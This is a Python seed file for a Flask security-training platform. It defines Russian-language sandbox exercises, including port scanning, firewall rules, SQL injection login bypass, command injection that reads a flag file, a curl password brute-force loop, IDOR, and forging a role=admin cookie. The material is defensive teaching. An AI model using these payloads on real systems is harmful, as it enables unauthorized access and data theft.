"""Базовый учебный контент, который создаётся командой `flask init-db`."""

from .extensions import db
from .models import Scenario

PORT_SCAN_DESCRIPTION = """Учебный узел `target` доступен из вашей песочницы по внутренней сети.
На нём запущены несколько сетевых сервисов.

1. Запустите песочницу — терминал откроется прямо в браузере.
2. Просканируйте TCP-порты узла `target`:

```sh
nmap -sT target
```

3. Определите все открытые TCP-порты.
4. Запишите их номера в файл `/home/student/answer.txt` через пробел или запятую,
заменив подсказки на найденные порты:

```sh
echo "ПОРТ1 ПОРТ2 ПОРТ3" > /home/student/answer.txt
```

5. Нажмите «Проверить задание». Проверочный bash-скрипт запустится внутри
контейнера и сравнит ваш ответ с реально открытыми портами.

Подсказка: порт считается открытым, если nmap показывает состояние `open`."""

HTTP_HEADERS_DESCRIPTION = """Веб-сервис на узле `target:8080` добавляет к ответам
служебный HTTP-заголовок. Ваша задача — найти его значение.

1. Запустите песочницу и откройте терминал.
2. Запросите только заголовки ответа:

```sh
curl -I http://target:8080
```

3. Найдите заголовок `X-SecureLab-Lesson` и скопируйте его значение
(строку после двоеточия).
4. Запишите значение в файл:

```sh
echo "ЗНАЧЕНИЕ" > /home/student/http_headers.txt
```

5. Нажмите «Проверить задание».

Подсказка: значение начинается с `SL-` и не содержит имени заголовка."""

HIDDEN_PATH_DESCRIPTION = """Веб-сервис `target:8080` содержит файл `robots.txt`,
в котором перечислены служебные пути. Один из них скрыт от индексации,
но доступен напрямую.

1. Запустите песочницу и откройте терминал.
2. Получите `robots.txt`:

```sh
curl http://target:8080/robots.txt
```

3. Найдите путь, закрытый директивой `Disallow`, и запросите его через curl.
4. В ответе будет строка с флагом. Запишите флаг в файл:

```sh
echo "ФЛАГ" > /home/student/hidden_path.txt
```

5. Нажмите «Проверить задание».

Подсказка: флаг имеет вид `SL{...}`; записывать нужно только его."""

SERVICE_BANNERS_DESCRIPTION = """На узле `target` работают SSH- и MySQL-подобные
сервисы, которые при подключении сообщают свои баннеры с версиями.

1. Запустите песочницу и откройте терминал.
2. Получите баннер SSH (порт 2222):

```sh
nc target 2222
```

3. Получите баннер MySQL (порт 3306):

```sh
nc target 3306
```

4. Определите названия программ и их версии.
5. Запишите обе версии в файл `/home/student/banners.txt`, например:

```sh
echo "OpenSSH_X.Y MySQL_Z.W" > /home/student/banners.txt
```

6. Нажмите «Проверить задание».

Подсказка: достаточно указать `OpenSSH_<версия>` и `MySQL <версия>`.
Можно также использовать `nmap -sV target`."""

FIREWALL_DESCRIPTION = """Учебный узел `target` слушает несколько портов. В этом задании
вы составите файл с правилами iptables, не применяя их к реальной сети.

1. Запустите песочницу и откройте терминал.
2. Посмотрите, какие порты сейчас открыты:

```sh
nmap -sT target
```

3. Создайте файл `/home/student/firewall_rules.txt` и запишите в него правила:
оставьте доступным порт `8080`, закройте `2222` и `3306`.

```sh
iptables -A INPUT -i lo -j ACCEPT
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -A INPUT -p tcp --dport 8080 -j ACCEPT
iptables -A INPUT -p tcp --dport 2222 -j DROP
iptables -A INPUT -p tcp --dport 3306 -j DROP
iptables -P INPUT DROP
```

4. Нажмите «Проверить задание». Скрипт сравнит содержимое файла
с ожидаемым набором правил.

Подсказка: правила `lo` и `ESTABLISHED,RELATED` должны идти до `INPUT DROP`,
иначе рабочие соединения будут закрыты."""

SQLI_LOGIN_DESCRIPTION = """Форма входа на `target:8080` собирает SQL-запрос
конкатенацией строк и не проверяет ввод. Ваша задача — обойти проверку пароля
и получить учебный флаг.

1. Запустите песочницу и откройте терминал.
2. Посмотрите на форму входа:

```sh
curl -i http://target:8080/login
```

3. Отправьте логин с инъекцией в поле `username`:

```sh
curl -i -X POST http://target:8080/login --data-urlencode "username=' OR '1'='1'--" --data-urlencode "password=x"
```

4. В ответе будет строка с флагом `SL{...}`. Запишите флаг в файл:

```sh
echo "ФЛАГ" > /home/student/sqli.txt
```

5. Нажмите «Проверить задание».

Подсказка: кавычка закрывает строку, `--` комментирует остаток запроса,
а условие `'1'='1` всегда истинно."""

COMMAND_INJECTION_DESCRIPTION = """Диагностический маршрут `target:8080/diag`
принимает имя хоста и передаёт его в shell без проверки. Ваша задача —
выполнить свою команду и получить учебный флаг.

1. Запустите песочницу и откройте терминал.
2. Проверьте обычный запрос:

```sh
curl "http://target:8080/diag?host=127.0.0.1"
```

3. Добавьте к параметру `host` разделитель команд и прочитайте файл с флагом:

```sh
curl "http://target:8080/diag?host=127.0.0.1;cat /tmp/securelab_cmdinj_flag.txt"
```

4. Запишите полученный флаг в файл:

```sh
echo "ФЛАГ" > /home/student/cmdinj.txt
```

5. Нажмите «Проверить задание».

Подсказка: команды в shell разделяют `;`, `&&` и `|`; сервер не должен
передавать ввод пользователя в оболочку."""

WEB_BRUTEFORCE_DESCRIPTION = """Форма `target:8080/admin-login` проверяет пароль
без ограничения числа попыток. В песочнице лежит учебный словарь
`/opt/securelab/wordlists/passwords.txt`.

1. Запустите песочницу и откройте терминал.
2. Посмотрите на форму входа:

```sh
curl -i http://target:8080/admin-login
```

3. Переберите пароли из словаря и запомните тот, при котором сервер отвечает `200`:

```sh
for p in $(cat /opt/securelab/wordlists/passwords.txt); do
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST -d "password=$p" http://target:8080/admin-login)
  echo "$code $p"
done
```

4. Запишите найденный пароль в файл:

```sh
echo "ПАРОЛЬ" > /home/student/bruteforce.txt
```

5. Нажмите «Проверить задание».

Подсказка: успешный вход возвращает `200`, неверный пароль — `401`."""

IDOR_ACCESS_DESCRIPTION = """Маршрут `target:8080/api/profile` возвращает профиль
по номеру `id` и не проверяет, кому он принадлежит. Ваша задача — прочитать
чужой профиль и получить учебный флаг.

1. Запустите песочницу и откройте терминал.
2. Откройте свой профиль:

```sh
curl "http://target:8080/api/profile?id=1"
```

3. Запросите профиль с другим идентификатором:

```sh
curl "http://target:8080/api/profile?id=2"
```

4. В ответе будет строка с флагом. Запишите флаг в файл:

```sh
echo "ФЛАГ" > /home/student/idor.txt
```

5. Нажмите «Проверить задание».

Подсказка: IDOR — это доступ к объекту по прямому идентификатору без проверки
прав на сервере."""

COOKIE_TAMPERING_DESCRIPTION = """Страница `target:8080/cabinet` решает, показывать
ли админский раздел, только по значению cookie `role`. Ваша задача — подменить
cookie и получить учебный флаг.

1. Запустите песочницу и откройте терминал.
2. Запросите страницу без cookie:

```sh
curl -i http://target:8080/cabinet
```

3. Подставьте роль администратора в заголовке `Cookie`:

```sh
curl -i -H "Cookie: role=admin" http://target:8080/cabinet
```

4. В ответе будет строка с флагом. Запишите флаг в файл:

```sh
echo "ФЛАГ" > /home/student/cookie.txt
```

5. Нажмите «Проверить задание».

Подсказка: сервер не должен доверять роли, которую клиент хранит в cookie."""

# Описания из предыдущего сида: нужны, чтобы обновить уже созданные сценарии
# при повторном `flask init-db` и не затирать ручные правки из админки.
LEGACY_DESCRIPTIONS = {
    "port-scan": """Учебный узел `target` доступен из вашей песочницы по внутренней сети.
На нём запущены несколько сетевых сервисов.

1. Запустите песочницу — терминал откроется прямо в браузере.
2. Просканируйте TCP-порты узла `target`. Например:
   nmap -sT target
3. Определите все открытые TCP-порты.
4. Запишите их номера в файл `/home/student/answer.txt` через пробел или запятую,
   заменив подсказки на найденные порты:
   echo "ПОРТ1 ПОРТ2 ПОРТ3" > /home/student/answer.txt
5. Нажмите «Проверить задание». Проверочный bash-скрипт запустится внутри
   контейнера и сравнит ваш ответ с реально открытыми портами.

Подсказка: порт считается открытым, если nmap показывает состояние `open`.""",
    "http-headers": """Веб-сервис на узле `target:8080` добавляет к ответам
служебный HTTP-заголовок. Ваша задача — найти его значение.

1. Запустите песочницу и откройте терминал.
2. Запросите только заголовки ответа:
   curl -I http://target:8080
3. Найдите заголовок `X-SecureLab-Lesson` и скопируйте его значение
   (строку после двоеточия).
4. Запишите значение в файл:
   echo "ЗНАЧЕНИЕ" > /home/student/http_headers.txt
5. Нажмите «Проверить задание».

Подсказка: значение начинается с `SL-` и не содержит имени заголовка.""",
    "hidden-path": """Веб-сервис `target:8080` содержит файл `robots.txt`,
в котором перечислены служебные пути. Один из них скрыт от индексации,
но доступен напрямую.

1. Запустите песочницу и откройте терминал.
2. Получите `robots.txt`:
   curl http://target:8080/robots.txt
3. Найдите путь, закрытый директивой `Disallow`, и запросите его через curl.
4. В ответе будет строка с флагом. Запишите флаг в файл:
   echo "ФЛАГ" > /home/student/hidden_path.txt
5. Нажмите «Проверить задание».

Подсказка: флаг имеет вид `SL{...}`; записывать нужно только его.""",
    "service-banners": """На узле `target` работают SSH- и MySQL-подобные
сервисы, которые при подключении сообщают свои баннеры с версиями.

1. Запустите песочницу и откройте терминал.
2. Получите баннер SSH (порт 2222):
   nc target 2222
3. Получите баннер MySQL (порт 3306):
   nc target 3306
4. Определите названия программ и их версии.
5. Запишите обе версии в файл `/home/student/banners.txt`, например:
   echo "OpenSSH_X.Y MySQL_Z.W" > /home/student/banners.txt
6. Нажмите «Проверить задание».

Подсказка: достаточно указать `OpenSSH_<версия>` и `MySQL <версия>`.
Можно также использовать `nmap -sV target`.""",
}

DEMO_SCENARIOS = [
    {
        "slug": "port-scan",
        "title": "Сканирование портов",
        "summary": (
            "Найдите открытые TCP-сервисы учебного узла с помощью nmap "
            "и сохраните результат в файл ответа."
        ),
        "description": PORT_SCAN_DESCRIPTION,
        "difficulty": "Начальный",
        "category": "Сканирование сети",
        "estimated_minutes": 10,
        "points": 100,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/port_scan.sh",
        "order_index": 1,
    },
    {
        "slug": "http-headers",
        "title": "Анализ HTTP-заголовков",
        "summary": (
            "Изучите HTTP-ответ учебного сервера и найдите служебный заголовок X-SecureLab-Lesson."
        ),
        "description": HTTP_HEADERS_DESCRIPTION,
        "difficulty": "Начальный",
        "category": "Веб-безопасность",
        "estimated_minutes": 10,
        "points": 100,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/http_headers.sh",
        "order_index": 2,
    },
    {
        "slug": "hidden-path",
        "title": "Скрытый путь в robots.txt",
        "summary": (
            "Проанализируйте robots.txt, найдите закрытый от индексации путь "
            "и получите учебный флаг."
        ),
        "description": HIDDEN_PATH_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Веб-безопасность",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/hidden_path.sh",
        "order_index": 3,
    },
    {
        "slug": "service-banners",
        "title": "Баннеры сетевых сервисов",
        "summary": (
            "Определите версии SSH и MySQL по баннерам, которые сервисы выдают при подключении."
        ),
        "description": SERVICE_BANNERS_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Разведка сервисов",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/service_banners.sh",
        "order_index": 4,
    },
    {
        "slug": "basic-firewall",
        "title": "Настройка базового Firewall",
        "summary": (
            "Составьте правила iptables: оставьте доступным веб-сервис 8080 "
            "и закройте лишние порты 2222 и 3306."
        ),
        "description": FIREWALL_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Защита сети",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/firewall_rules.sh",
        "order_index": 5,
    },
    {
        "slug": "sqli-login",
        "title": "SQL-инъекция: обход входа",
        "summary": (
            "Обойдите проверку пароля через SQL-инъекцию в форме входа и получите учебный флаг."
        ),
        "description": SQLI_LOGIN_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Сетевые атаки",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/sqli_login.sh",
        "order_index": 10,
    },
    {
        "slug": "command-injection",
        "title": "Command Injection в диагностике",
        "summary": (
            "Используйте непроверенный параметр диагностического маршрута, "
            "чтобы выполнить команду на учебном узле."
        ),
        "description": COMMAND_INJECTION_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Сетевые атаки",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/command_injection.sh",
        "order_index": 11,
    },
    {
        "slug": "web-bruteforce",
        "title": "Подбор пароля веб-формы",
        "summary": (
            "Переберите учебный словарь паролей и найдите пароль, "
            "который принимает форма администратора."
        ),
        "description": WEB_BRUTEFORCE_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Сетевые атаки",
        "estimated_minutes": 20,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/web_bruteforce.sh",
        "order_index": 12,
    },
    {
        "slug": "idor-access",
        "title": "IDOR: чужой профиль по ID",
        "summary": (
            "Прочитайте профиль другого пользователя по прямому идентификатору "
            "и получите учебный флаг."
        ),
        "description": IDOR_ACCESS_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Сетевые атаки",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/idor_access.sh",
        "order_index": 13,
    },
    {
        "slug": "cookie-tampering",
        "title": "Подмена cookie роли",
        "summary": (
            "Подмените cookie с ролью и получите доступ к админскому разделу учебного узла."
        ),
        "description": COOKIE_TAMPERING_DESCRIPTION,
        "difficulty": "Средний",
        "category": "Сетевые атаки",
        "estimated_minutes": 15,
        "points": 120,
        "target_host": "target",
        "check_script": "/opt/securelab/checks/cookie_tampering.sh",
        "order_index": 14,
    },
]


def seed_scenarios() -> None:
    """Идемпотентно добавляет сценарии и обновляет описания старого формата."""
    changed = False

    for data in DEMO_SCENARIOS:
        scenario = Scenario.query.filter_by(slug=data["slug"]).first()
        if scenario is None:
            db.session.add(Scenario(**data))
            changed = True
            continue
        legacy = LEGACY_DESCRIPTIONS.get(data["slug"])
        if (
            legacy is not None
            and scenario.description == legacy
            and scenario.description != data["description"]
        ):
            scenario.description = data["description"]
            changed = True

    if changed:
        db.session.commit()
